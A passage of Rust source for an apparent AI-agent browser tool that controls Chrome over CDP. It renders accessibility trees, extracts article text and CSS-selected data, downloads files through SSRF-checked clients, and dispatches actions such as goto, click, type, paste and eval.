                // Any other token ends a pending `function`/`=>` body.
                fn_awaiting_paren = false;
                next_brace_is_fn = false;
                i += 1;
            }
        }
    }

    false
}

/// Pure formatting of a selector-failure diagnostic, given an already-fetched
/// interactive-element menu. Split out from the async `selector_error` helper so
/// the wording (invalid-vs-missing, menu presence) is unit-testable without a
/// live browser session. `elements` is `None` only when enumeration itself
/// failed (a page that genuinely has no interactive elements is an empty list).
fn format_selector_error(
    sel: &str,
    invalid: bool,
    detail: Option<&str>,
    waited_secs: Option<u64>,
    elements: Option<&[serde_json::Value]>,
) -> String {
    let el_list = match elements {
        Some(list) => serde_json::to_string_pretty(list)
            .unwrap_or_else(|_| "(unable to enumerate elements)".into()),
        None => "(unable to enumerate elements — the page may be restricted)".into(),
    };

    let head = if invalid {
        let d = detail.unwrap_or("unparseable selector");
        format!(
            "Invalid CSS selector '{sel}': {d}.\n\
             Tip: check selector syntax — e.g. attribute values with spaces must be quoted ([value=\"ok\"]).\n\n"
        )
    } else {
        let waited = waited_secs
            .map(|s| format!(" within {s}s"))
            .unwrap_or_default();
        format!("Element '{sel}' not found{waited}.\n\n")
    };

    format!("{head}Available interactive elements (first 15):\n{el_list}")
}

fn ax_id(val: &serde_json::Value) -> Option<String> {
    val.as_str()
        .map(str::to_owned)
        .or_else(|| val.as_i64().map(|n| n.to_string()))
        .or_else(|| val.as_u64().map(|n| n.to_string()))
}

fn format_ax_tree(nodes: &[serde_json::Value]) -> String {
    let by_id: HashMap<String, &serde_json::Value> = nodes
        .iter()
        .filter_map(|n| Some((ax_id(n.get("nodeId")?)?, n)))
        .collect();

    let Some(root_id) = find_ax_root(nodes, &by_id) else {
        return "(empty accessibility tree)".into();
    };

    let mut out = String::new();
    let mut rendered = 0;
    let truncated = render_ax_node(
        &root_id,
        &by_id,
        0,
        &mut out,
        &mut rendered,
        MAX_AX_TREE_LINES,
    );
    if out.is_empty() {
        return "(empty accessibility tree)".into();
    }
    if truncated {
        let _ = writeln!(out, "… (truncated after {MAX_AX_TREE_LINES} lines)");
    }
    out
}

/// Locate the root node: the first node with no `parentId` (or one that does
/// not reference an existing node), falling back to the first node — Chrome
/// emits `getFullAXTree` results in depth-first order with the root first.
fn find_ax_root(
    nodes: &[serde_json::Value],
    by_id: &HashMap<String, &serde_json::Value>,
) -> Option<String> {
    let root = nodes.iter().find_map(|n| {
        let id = ax_id(n.get("nodeId")?)?;
        let is_root = match n.get("parentId").and_then(ax_id) {
            None => true,
            Some(parent) => !by_id.contains_key(&parent),
        };
        is_root.then_some(id)
    });
    root.or_else(|| nodes.first().and_then(|n| n.get("nodeId")).and_then(ax_id))
}

/// Render a subtree, returning `true` once `max_lines` lines have been
/// rendered so callers can stop early.
fn render_ax_node(
    id: &str,
    by_id: &HashMap<String, &serde_json::Value>,
    depth: usize,
    out: &mut String,
    rendered: &mut usize,
    max_lines: usize,
) -> bool {
    let Some(node) = by_id.get(id) else {
        return false;
    };

    let ignored = node
        .get("ignored")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);
    let role = node
        .pointer("/role/value")
        .and_then(|v| v.as_str())
        .unwrap_or("");
    let name = node
        .pointer("/name/value")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .trim();
    let value = node
        .pointer("/value/value")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .trim();

    let skip_self = ignored || matches!(role, "" | "none" | "generic" | "InlineTextBox");
    let next_depth = if skip_self {
        depth
    } else {
        if *rendered >= max_lines {
            return true;
        }
        *rendered += 1;
        let indent = "  ".repeat(depth);
        let _ = write!(out, "{indent}[{role}]");
        if !name.is_empty() {
            let _ = write!(out, " {name:?}");
        }
        if !value.is_empty() && value != name {
            let _ = write!(out, " value={value:?}");
        }
        if let Some(props) = node.get("properties").and_then(|v| v.as_array()) {
            for prop in props {
                let p_name = prop.get("name").and_then(|v| v.as_str()).unwrap_or("");
                let p_val = prop.pointer("/value/value");
                match (p_name, p_val) {
                    ("focused" | "disabled" | "checked" | "expanded" | "selected", Some(v))
                        if v.as_bool() == Some(true) =>
                    {
                        let _ = write!(out, " ({p_name})");
                    }
                    ("level", Some(v)) if v.as_u64().is_some() => {
                        let _ = write!(out, " level={}", v.as_u64().unwrap());
                    }
                    _ => {}
                }
            }
        }
        out.push('\n');
        depth + 1
    };

    if let Some(children) = node.get("childIds").and_then(|v| v.as_array()) {
        for child_id in children.iter().filter_map(ax_id) {
            if render_ax_node(&child_id, by_id, next_depth, out, rendered, max_lines) {
                return true;
            }
        }
    }
    false
}

/// Extract structured data (inner text, all attributes, and a resolved
/// `href`) from every element matching `selector` in an HTML `source`.
///
/// This is the CSS-selector extraction engine behind the `extract` action.
/// It parses the rendered HTML once with `scraper` and returns a JSON object:
/// `{ selector, count, truncated, items: [{ text, attrs, href }] }`.
fn extract_from_html(source: &str, selector: &str) -> Result<serde_json::Value> {
    let document = Html::parse_document(source);
    let sel = Selector::parse(selector)
        .map_err(|e| anyhow::anyhow!("Invalid CSS selector '{selector}': {e}"))?;
    let anchor_sel = Selector::parse("a[href]").expect("'a[href]' is a valid CSS selector");

    let matches: Vec<ElementRef> = document.select(&sel).collect();
    let truncated = matches.len() > MAX_EXTRACT_ELEMENTS;

    let items: Vec<serde_json::Value> = matches
        .iter()
        .take(MAX_EXTRACT_ELEMENTS)
        .map(|element| {
            let text: String = element.text().collect();
            let attrs: serde_json::Map<String, serde_json::Value> = element
                .value()
                .attrs
                .iter()
                .map(|(name, value)| {
                    (
                        name.local.to_string(),
                        serde_json::Value::String(value.to_string()),
                    )
                })
                .collect();
            let href = element.attr("href").map(str::to_owned).or_else(|| {
                element
                    .select(&anchor_sel)
                    .next()
                    .and_then(|a| a.attr("href").map(str::to_owned))
            });
            serde_json::json!({
                "text": text.trim(),
                "attrs": attrs,
                "href": href,
            })
        })
        .collect();

    Ok(serde_json::json!({
        "selector": selector,
        "count": items.len(),
        "truncated": truncated,
        "items": items,
    }))
}

fn is_noise_element(el: &scraper::node::Element) -> bool {
    if matches!(
        el.name(),
        "script"
            | "style"
            | "noscript"
            | "nav"
            | "header"
            | "footer"
            | "aside"
            | "svg"
            | "iframe"
            | "template"
    ) {
        return true;
    }
    el.attr("aria-hidden")
        .is_some_and(|v| v.eq_ignore_ascii_case("true"))
}

fn is_block_tag(tag: &str) -> bool {
    matches!(
        tag,
        "p" | "div"
            | "section"
            | "article"
            | "main"
            | "li"
            | "ul"
            | "ol"
            | "h1"
            | "h2"
            | "h3"
            | "h4"
            | "h5"
            | "h6"
            | "blockquote"
            | "pre"
            | "tr"
            | "dt"
            | "dd"
            | "figure"
            | "figcaption"
    )
}

fn collect_clean_text(element: ElementRef<'_>, out: &mut String) {
    for child in element.children() {
        match child.value() {
            Node::Element(el) => {
                if is_noise_element(el) {
                    continue;
                }
                if el.name() == "br" {
                    out.push('\n');
                    continue;
                }
                let block = is_block_tag(el.name());
                if block && !out.ends_with('\n') && !out.is_empty() {
                    out.push('\n');
                }
                if let Some(child_el) = ElementRef::wrap(child) {
                    collect_clean_text(child_el, out);
                }
                if block && !out.ends_with('\n') {
                    out.push('\n');
                }
            }
            Node::Text(text) => {
                out.push_str(&text.text);
            }
            _ => {}
        }
    }
}

fn normalize_captured_text(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut consecutive_blank = 0usize;
    for line in raw.lines() {
        let trimmed = line.split_whitespace().collect::<Vec<_>>().join(" ");
        if trimmed.is_empty() {
            if !out.is_empty() && consecutive_blank == 0 {
                out.push('\n');
                consecutive_blank += 1;
            }
        } else {
            if !out.is_empty() {
                out.push('\n');
            }
            out.push_str(&trimmed);
            consecutive_blank = 0;
        }
    }
    out
}

/// Extracts clean, readable main-content text from an HTML document.
///
/// Prefers `<article>`, `<main>`, or `[role="main"]` when present and
/// non-trivial, falling back to `<body>`. Strips boilerplate elements
/// (`nav`, `header`, `footer`, `aside`, `script`, `style`, etc.) and collapses
/// excessive whitespace.
fn extract_clean_article(html: &str) -> String {
    let document = Html::parse_document(html);
    for candidate_sel in ["article", "main", "[role=\"main\"]"] {
        if let Ok(sel) = Selector::parse(candidate_sel) {
            let mut best = String::new();
            for el in document.select(&sel) {
                let mut buf = String::new();
                collect_clean_text(el, &mut buf);
                let cleaned = normalize_captured_text(&buf);
                if cleaned.len() > best.len() {
                    best = cleaned;
                }
            }
            if best.len() >= 40 {
                return best;
            }
        }
    }

    if let Ok(body_sel) = Selector::parse("body")
        && let Some(body) = document.select(&body_sel).next()
    {
        let mut buf = String::new();
        collect_clean_text(body, &mut buf);
        return normalize_captured_text(&buf);
    }

    let mut buf = String::new();
    collect_clean_text(document.root_element(), &mut buf);
    normalize_captured_text(&buf)
}

/// Download a URL to a local file using the SSRF-protected HTTP client.
///
/// Follows up to `MAX_URL_PIN_REDIRECTS` redirects, streams the response body
/// to disk in chunks, and enforces `MAX_DOWNLOAD_BYTES` as a hard cap.
/// Returns the final resolved URL, content type, and byte count.
async fn download_url_to_file(
    raw_url: &str,
    out_path: &std::path::Path,
    http_allow_private: bool,
    http_allowed_cidrs: &[String],
) -> Result<(String, String, u64)> {
    let policy = SsrfPolicy::from_config(http_allow_private, http_allowed_cidrs);
    let mut target_url =
        Url::parse(raw_url.trim()).with_context(|| format!("Invalid URL: '{raw_url}'"))?;

    // Ensure parent directory exists.
    if let Some(parent) = out_path.parent() {
        std::fs::create_dir_all(parent)
            .with_context(|| format!("Failed to create directory {}", parent.display()))?;
    }

    let mut resp = None;
    for _ in 0..=MAX_URL_PIN_REDIRECTS {
        let addrs = validate_public_url(&target_url, &policy).await?;
        let client = build_pinned_client(&target_url, &addrs)?;
        let r = client
            .get(target_url.as_str())
            .send()
            .await
            .with_context(|| format!("Failed to download '{target_url}'"))?;

        if r.status().is_redirection() {
            let loc = r
                .headers()
                .get(reqwest::header::LOCATION)
                .and_then(|v| v.to_str().ok())
                .context("Redirect response missing Location header")?;
            target_url = target_url
                .join(loc)
                .with_context(|| format!("Invalid redirect target '{loc}'"))?;
            continue;
        }

        if !r.status().is_success() {
            bail!("HTTP {} while downloading '{target_url}'", r.status());
        }
        resp = Some(r);
        break;
    }

    let resp = resp.ok_or_else(|| {
        anyhow::anyhow!("Too many redirects (>{MAX_URL_PIN_REDIRECTS}) while downloading '{raw_url}'")
    })?;

    let content_type = resp
        .headers()
        .get(reqwest::header::CONTENT_TYPE)
        .and_then(|v| v.to_str().ok())
        .unwrap_or("application/octet-stream")
        .to_string();

    // Stream to file with a hard byte cap.
    let mut file = std::fs::File::create(out_path).with_context(|| {
        format!("Failed to create output file {}", out_path.display())
    })?;
    use std::io::Write as _;

    let mut bytes_written: u64 = 0;
    let mut stream = resp.bytes_stream();
    while let Some(chunk) = stream.next().await {
        let chunk = chunk.with_context(|| format!("Error reading response from '{target_url}'"))?;
        let remaining = MAX_DOWNLOAD_BYTES.saturating_sub(bytes_written);
        if remaining == 0 {
            bail!(
                "Download from '{target_url}' exceeded the {MAX_DOWNLOAD_BYTES}-byte limit; \
                 file was truncated."
            );
        }
        let take = chunk.len().min(remaining as usize);
        file.write_all(&chunk[..take])
            .with_context(|| format!("Failed to write to {}", out_path.display()))?;
        bytes_written += take as u64;
        if take < chunk.len() {
            bail!(
                "Download from '{target_url}' exceeded the {MAX_DOWNLOAD_BYTES}-byte limit; \
                 file was truncated."
            );
        }
    }

    let final_url = target_url.to_string();
    Ok((final_url, content_type, bytes_written))
}

/// Derive a reasonable filename from a URL's path (last segment), falling back
/// to a timestamp-based name when the URL has no usable extension.
fn derive_filename(url: &Url) -> String {
    let path = url.path();
    let last_segment = path.rsplit('/').next().unwrap_or("");
    if !last_segment.is_empty() && last_segment.contains('.') {
        // Sanitize: keep only alphanumeric, dot, dash, underscore.
        let sanitized: String = last_segment
            .chars()
            .filter(|c| c.is_ascii_alphanumeric() || *c == '.' || *c == '-' || *c == '_')
            .collect();
        if !sanitized.is_empty() && sanitized != "." {
            return sanitized;
        }
    }
    // Fallback: timestamp-based name.
    format!(
        "download_{}",
        chrono::Local::now().format("%Y%m%d_%H%M%S_%3f")
    )
}

pub(crate) async fn capture_page_for_pin(
    config: &crate::config::Config,
    tab_id: Option<&str>,
    mode: Option<CaptureMode>,
    selector: Option<&str>,
) -> Result<(String, String, String, String)> {
    let reg = BrowserRegistry::global();
    let session = reg
        .get_or_init(
            config.browser.cdp_port,
            &config.browser.cdp_user_data_dir,
            tab_id,
        )
        .await?;
    let url = session.current_url().await.unwrap_or_default();
    let title = session.title().await.unwrap_or_default();
    let mode = mode.unwrap_or(CaptureMode::Auto);
    let sel = selector.map(str::trim).filter(|s| !s.is_empty());

    let (captured_kind, body) = if let Some(css) = sel {
        let text = session
            .read_selector_text(css, Duration::from_secs(DEFAULT_WAIT_SECS))
            .await?;
        (format!("selector ({css})"), normalize_captured_text(&text))
    } else {
        match mode {
            CaptureMode::Selection => {
                let selected = session.read_selection().await?;
                if selected.is_empty() {
                    bail!("No text is currently highlighted in the active browser tab.");
                }
                ("selection".to_string(), selected)
            }
            CaptureMode::Article => {
                let html = session.get_outer_html().await?;
                ("article".to_string(), extract_clean_article(&html))
            }
            CaptureMode::Full => {
                let text = session.read_page_text().await?;
                ("full".to_string(), text.trim().to_string())
            }
            CaptureMode::Auto => {
                let selected = session.read_selection().await.unwrap_or_default();
                if !selected.is_empty() {
                    ("selection".to_string(), selected)
                } else {
                    let html = session.get_outer_html().await?;
                    ("article".to_string(), extract_clean_article(&html))
                }
            }
        }
    };

    let display_title = if title.trim().is_empty() {
        url.clone()
    } else {
        title.trim().to_string()
    };

    Ok((url, display_title, captured_kind, body))
}

const MAX_URL_PIN_FETCH_BYTES: usize = 2 * 1024 * 1024;
const MAX_URL_PIN_REDIRECTS: usize = 5;
/// Maximum bytes to download via `browser:download` (default 200 MiB).
const MAX_DOWNLOAD_BYTES: u64 = 200 * 1024 * 1024;

fn is_binary_content_type(content_type: &str) -> bool {
    let media_type = content_type
        .split(';')
        .next()
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    ["image/", "audio/", "video/", "font/"]
        .iter()
        .any(|p| media_type.starts_with(p))
        || matches!(
            media_type.as_str(),
            "application/octet-stream"
                | "application/pdf"
                | "application/zip"
                | "application/gzip"
                | "application/x-tar"
                | "application/wasm"
        )
}

fn extract_html_title(html: &str) -> Option<String> {
    let doc = Html::parse_document(html);
    let sel = Selector::parse("title").ok()?;
    let title = doc
        .select(&sel)
        .next()?
        .text()
        .collect::<String>()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    (!title.is_empty()).then_some(title)
}

fn extract_selector_text_from_html(html: &str, css: &str) -> Result<String> {
    let doc = Html::parse_document(html);
    let sel = Selector::parse(css)
        .map_err(|e| anyhow::anyhow!("Invalid CSS selector '{css}': {e}"))?;
    let mut out = String::new();
    for el in doc.select(&sel) {
        if !out.is_empty() {
            out.push('\n');
        }
        collect_clean_text(el, &mut out);
    }
    let cleaned = normalize_captured_text(&out);
    if cleaned.is_empty() {
        bail!("Selector '{css}' matched no text on the fetched page.");
    }
    Ok(cleaned)
}

fn extract_full_body_text(html: &str) -> String {
    let doc = Html::parse_document(html);
    let mut buf = String::new();
    if let Ok(body_sel) = Selector::parse("body")
        && let Some(body) = doc.select(&body_sel).next()
    {
        collect_clean_text(body, &mut buf);
    } else {
        collect_clean_text(doc.root_element(), &mut buf);
    }
    normalize_captured_text(&buf)
}

pub(crate) async fn capture_url_for_pin(
    config: &crate::config::Config,
    raw_url: &str,
    mode: Option<CaptureMode>,
    selector: Option<&str>,
) -> Result<(String, String, String, String)> {
    let mode = mode.unwrap_or(CaptureMode::Auto);
    if mode == CaptureMode::Selection && selector.is_none() {
        bail!("Selection mode requires an open browser tab; omit 'selection' or use 'article'/'full' when pinning a URL directly.");
    }

    let policy = SsrfPolicy::from_config(
        config.app.http_allow_private,
        &config.app.http_allowed_cidrs,
    );
    let mut target_url =
        Url::parse(raw_url.trim()).with_context(|| format!("Invalid URL: '{raw_url}'"))?;

    let mut resp = None;
    for _ in 0..=MAX_URL_PIN_REDIRECTS {
        let addrs = validate_public_url(&target_url, &policy).await?;
        let client = build_pinned_client(&target_url, &addrs)?;
        let r = client
            .get(target_url.as_str())
            .send()
            .await
            .with_context(|| format!("Failed to fetch '{target_url}'"))?;

        if r.status().is_redirection() {
            let loc = r
                .headers()
                .get(reqwest::header::LOCATION)
                .and_then(|v| v.to_str().ok())
                .context("Redirect response missing Location header")?;
            target_url = target_url
                .join(loc)
                .with_context(|| format!("Invalid redirect target '{loc}'"))?;
            continue;
        }

        if !r.status().is_success() {
            bail!("HTTP {} while fetching '{target_url}'", r.status());
        }
        resp = Some(r);
        break;
    }

    let resp = resp.ok_or_else(|| {
        anyhow::anyhow!("Too many redirects (>{MAX_URL_PIN_REDIRECTS}) while fetching '{raw_url}'")
    })?;

    let content_type = resp
        .headers()
        .get(reqwest::header::CONTENT_TYPE)
        .and_then(|v| v.to_str().ok())
        .unwrap_or("")
        .to_ascii_lowercase();

    if is_binary_content_type(&content_type) {
        bail!("Refusing to pin binary content-type '{content_type}' from '{target_url}'");
    }

    let mut bytes = Vec::new();
    let mut stream = resp.bytes_stream();
    while let Some(chunk) = stream.next().await {
        let chunk = chunk.with_context(|| format!("Error reading response from '{target_url}'"))?;
        let remaining = MAX_URL_PIN_FETCH_BYTES.saturating_sub(bytes.len());
        if remaining == 0 {
            break;
        }
        let take = chunk.len().min(remaining);
        bytes.extend_from_slice(&chunk[..take]);
        if take < chunk.len() || bytes.len() >= MAX_URL_PIN_FETCH_BYTES {
            break;
        }
    }

    let raw_text = String::from_utf8_lossy(&bytes).into_owned();
    let final_url = target_url.to_string();
    let sel = selector.map(str::trim).filter(|s| !s.is_empty());

    let is_plain = content_type.starts_with("text/plain")
        || content_type.starts_with("text/markdown")
        || content_type.starts_with("application/json");

    if is_plain {
        let trimmed = raw_text.trim().to_string();
        if trimmed.is_empty() {
            bail!("Fetched '{final_url}', but the response body was empty.");
        }
        return Ok((
            final_url.clone(),
            final_url,
            "url (plain)".to_string(),
            trimmed,
        ));
    }

    let title = extract_html_title(&raw_text).unwrap_or_else(|| final_url.clone());
    let (captured_kind, body) = if let Some(css) = sel {
        (
            format!("url selector ({css})"),
            extract_selector_text_from_html(&raw_text, css)?,
        )
    } else if mode == CaptureMode::Full {
        ("url (full)".to_string(), extract_full_body_text(&raw_text))
    } else {
        ("url (article)".to_string(), extract_clean_article(&raw_text))
    };

    if body.trim().is_empty() {
        bail!("Fetched '{final_url}', but no readable text could be extracted.");
    }

    Ok((final_url, title, captured_kind, body))
}

impl AsyncTool for Tool {
    const NAME: &'static str = "browser";
    const DESCRIPTION: &'static str = "Controls a visible Chrome browser via CDP to render JS pages, track and list open tabs, capture highlighted selections or clean main article content, interact with DOM elements (by CSS selector or `label`), hover, press keys, wait for elements, locate elements by natural-language description, remove elements from the DOM, evaluate JavaScript, extract structured data, list interactive elements (with optional `text` and `scope` filters), paste large text into input/textarea/contenteditable fields, capture accessibility tree snapshots, and take screenshots. Attaches to a running Chrome on browser.cdp_port (following the active tab unless tab_id is specified), or spawns a visible Chrome instance if none is listening.";
    const SUBACTIONS: &'static [&'static str] = &[
        "goto",
        "read",
        "capture",
        "tabs",
        "click",
        "hover",
        "type",
        "paste",
        "key",
        "wait_for",
        "eval",
        "extract",
        "find",
        "locate",
        "remove",
        "download",
        "screenshot",
        "snapshot",
        "status",
        "close",
    ];
    const PARAM_HINT: &'static str = "<action> [url|selector|mode|key|description] [text|source|scope] [key=val]";
    const SHORT_SUMMARY: &'static str = "Control a visible Chrome browser via CDP (navigate, capture, tabs, read, click, hover, type, paste, key, wait_for, eval, extract, find, locate, remove, screenshot, snapshot).";
    type Args = BrowserArgs;

    fn positional_keys(
        token: &str,
        map: &serde_json::Map<String, serde_json::Value>,
    ) -> &'static [&'static str] {
        if !map.contains_key("action") && Self::SUBACTIONS.contains(&token) {
            &["action"]
        } else {
            match map
                .get("action")
                .and_then(serde_json::Value::as_str)
                .unwrap_or("")
            {
                "goto" => &["url", "selector"],
                "read" | "click" | "hover" | "wait_for" | "remove" => &["selector"],
                "capture" => &["mode", "selector"],
                "type" => &["selector", "text"],
                "paste" => &["selector", "text", "source"],
                "key" => &["key", "selector"],
                "find" => &["text", "scope"],
                "locate" => &["description", "scope"],
                "eval" => &["script"],
                "screenshot" => &["selector", "path"],
                "download" => &["url", "path"],
                _ => &[],
            }
        }
    }

    async fn execute(args: Self::Args, ctx: &ToolContext) -> Result<String> {
        let reg = BrowserRegistry::global();
        let wait_secs = args.wait_secs.unwrap_or(DEFAULT_WAIT_SECS).clamp(1, 60);
        let cdp_port = ctx.config.browser.cdp_port;
        let profile_dir = &ctx.config.browser.cdp_user_data_dir;
        let tab_sel = args.tab_id.as_deref();

        match args.action {
            BrowserAction::Close => reg.close().await,

            BrowserAction::Status => Ok(reg.status().await),

            BrowserAction::Tabs => {
                let pages = list_page_targets(cdp_port).await?;
                if pages.is_empty() {
                    return Ok("No open browser tabs found.".into());
                }
                let attached_id = reg
                    .session
                    .lock()
                    .await
                    .as_ref()
                    .map(|s| s.target_id.clone());
                let mut out = format!("Open browser tabs ({}):\n", pages.len());
                for (idx, p) in pages.iter().enumerate() {
                    let marker = if attached_id.as_deref() == Some(p.id.as_str()) {
                        "*"
                    } else {
                        " "
                    };
                    let title = if p.title.trim().is_empty() {
                        "(untitled)"
                    } else {
                        p.title.trim()
                    };
                    let _ = writeln!(out, "{marker} [{idx}] {title}\n      URL: {}\n      ID:  {}", p.url, p.id);
                }
                Ok(out.trim_end().to_string())
            }

            BrowserAction::Capture => {
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                let mode = args.mode.unwrap_or(CaptureMode::Auto);
                let sel = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty());

                let (captured_kind, body) = if let Some(css) = sel {
                    let text = session
                        .read_selector_text(css, Duration::from_secs(wait_secs))
                        .await?;
                    (format!("selector ({css})"), normalize_captured_text(&text))
                } else {
                    match mode {
                        CaptureMode::Selection => {
                            let selected = session.read_selection().await?;
                            if selected.is_empty() {
                                bail!("No text is currently highlighted in the active browser tab.");
                            }
                            ("selection".to_string(), selected)
                        }
                        CaptureMode::Article => {
                            let html = session.get_outer_html().await?;
                            ("article".to_string(), extract_clean_article(&html))
                        }
                        CaptureMode::Full => {
                            let text = session.read_page_text().await?;
                            ("full".to_string(), text.trim().to_string())
                        }
                        CaptureMode::Auto => {
                            let selected = session.read_selection().await.unwrap_or_default();
                            if !selected.is_empty() {
                                ("selection".to_string(), selected)
                            } else {
                                let html = session.get_outer_html().await?;
                                ("article".to_string(), extract_clean_article(&html))
                            }
                        }
                    }
                };

                let display_title = if title.trim().is_empty() {
                    url.as_str()
                } else {
                    title.trim()
                };
                Ok(format!(
                    "[Web Clip: {display_title}]\nURL: {url}\nCaptured: {captured_kind}\n\n{body}"
                ))
            }

            BrowserAction::Goto => {
                let raw_url = args
                    .url
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'url' is required for browser:goto")?;

                let parsed =
                    Url::parse(raw_url).with_context(|| format!("Invalid URL: '{raw_url}'"))?;

                let policy = SsrfPolicy::from_config(
                    ctx.config.app.http_allow_private,
                    &ctx.config.app.http_allowed_cidrs,
                );
                validate_public_url(&parsed, &policy).await?;

                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session.goto(parsed.as_str()).await?;

                if let Some(sel) = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                {
                    session
                        .wait_for_selector(sel, Duration::from_secs(wait_secs))
                        .await?;
                }

                let final_url = session.current_url().await?;
                let title = session.title().await.unwrap_or_default();
                Ok(format!("Navigated to: {final_url}\nTitle: {title}"))
            }

            BrowserAction::Read => {
                sleep(human_delay(200, 600)).await;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let has_target = args
                    .selector
                    .as_deref()
                    .is_some_and(|s| !s.trim().is_empty())
                    || args.label.as_deref().is_some_and(|s| !s.trim().is_empty());
                let text = if has_target {
                    let target = ElementTarget::from_args(
                        args.selector.as_deref(),
                        args.label.as_deref(),
                        args.scope.as_deref(),
                        "read",
                    )?;
                    session
                        .read_target_text(target, Duration::from_secs(wait_secs))
                        .await?
                } else {
                    session.read_page_text().await?
                };
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                Ok(format!("URL: {url}\nTitle: {title}\n\n{}", text.trim()))
            }

            BrowserAction::Click => {
                sleep(human_delay(200, 600)).await;
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "click",
                )?;
                let desc = target.display();
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session
                    .click_target(target, Duration::from_secs(wait_secs))
                    .await?;
                let url = session.current_url().await.unwrap_or_default();
                Ok(format!("Clicked {desc}. Current URL: {url}"))
            }

            BrowserAction::Hover => {
                sleep(human_delay(200, 600)).await;
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "hover",
                )?;
                let desc = target.display();
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session
                    .hover_target(target, Duration::from_secs(wait_secs))
                    .await?;
                Ok(format!("Hovered over {desc}."))
            }

            BrowserAction::Type => {
                sleep(human_delay(200, 600)).await;
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "type",
                )?;
                let desc = target.display();
                let text = args
                    .text
                    .as_deref()
                    .context("'text' is required for browser:type")?;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session
                    .type_target(target, text, args.clear, Duration::from_secs(wait_secs))
                    .await?;
                Ok(format!(
                    "Typed {} chars into {desc}.",
                    text.chars().count()
                ))
            }

            BrowserAction::Paste => {
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "paste",
                )?;
                let desc = target.display();
                let (text, label) = match (args.text, args.source) {
                    (Some(t), Some(_)) => (
                        t,
                        " [note: 'source' was ignored because 'text' was provided]",
                    ),
                    (Some(t), None) => (t, ""),
                    (None, Some(PasteSource::WorkspaceSnapshot)) => {
                        let ctx_clone = ctx.clone();
                        let snap = tokio::task::spawn_blocking(move || {
                            use super::BlockingTool;
                            super::workspace_snapshot::Tool::execute(
                                super::workspace_snapshot::WorkspaceSnapshotArgs {
                                    tree_only: Some(false),
                                },
                                &ctx_clone,
                            )
                        })
                        .await
                        .map_err(|e| anyhow::anyhow!("Snapshot task panicked: {e}"))??;
                        (snap, " (workspace_snapshot)")
                    }
                    (None, Some(PasteSource::WorkspaceSnapshotTree)) => {
                        let ctx_clone = ctx.clone();
                        let snap = tokio::task::spawn_blocking(move || {
                            use super::BlockingTool;
                            super::workspace_snapshot::Tool::execute(
                                super::workspace_snapshot::WorkspaceSnapshotArgs {
                                    tree_only: Some(true),
                                },
                                &ctx_clone,
                            )
                        })
                        .await
                        .map_err(|e| anyhow::anyhow!("Snapshot task panicked: {e}"))??;
                        (snap, " (workspace_snapshot tree)")
                    }
                    (None, None | Some(PasteSource::Clipboard)) => {
                        let clip = tokio::task::spawn_blocking(
                            crate::attachments::read_text_from_clipboard,
                        )
                        .await
                        .map_err(|e| anyhow::anyhow!("Clipboard task panicked: {e}"))??;
                        (clip, " from clipboard")
                    }
                };
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let contenteditable = session
                    .paste_target(target, &text, args.clear, Duration::from_secs(wait_secs))
                    .await?;
                if contenteditable {
                    Ok(format!(
                        "Pasted {} chars{label} into contenteditable {desc} (verify the editor accepted it).",
                        text.chars().count()
                    ))
                } else {
                    Ok(format!(
                        "Pasted {} chars{label} into {desc}.",
                        text.chars().count()
                    ))
                }
            }

            BrowserAction::Key => {
                let key = args
                    .key
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'key' is required for browser:key")?;
                let has_target = args
                    .selector
                    .as_deref()
                    .is_some_and(|s| !s.trim().is_empty())
                    || args.label.as_deref().is_some_and(|s| !s.trim().is_empty());
                let target = if has_target {
                    Some(ElementTarget::from_args(
                        args.selector.as_deref(),
                        args.label.as_deref(),
                        args.scope.as_deref(),
                        "key",
                    )?)
                } else {
                    None
                };
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session
                    .press_key(key, target, Duration::from_secs(wait_secs))
                    .await?;
                match target {
                    Some(t) => Ok(format!("Pressed key '{key}' on {}.", t.display())),
                    None => Ok(format!("Pressed key '{key}'.")),
                }
            }

            BrowserAction::WaitFor => {
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "wait_for",
                )?;
                let desc = target.display();
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session
                    .wait_for_target(target, Duration::from_secs(wait_secs))
                    .await?;
                Ok(format!("Element {desc} is present."))
            }

            BrowserAction::Eval => {
                let script = args
                    .script
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'script' is required for browser:eval")?;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let result = session.evaluate(script).await?;
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Extract => {
                sleep(human_delay(200, 600)).await;
                let selector = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
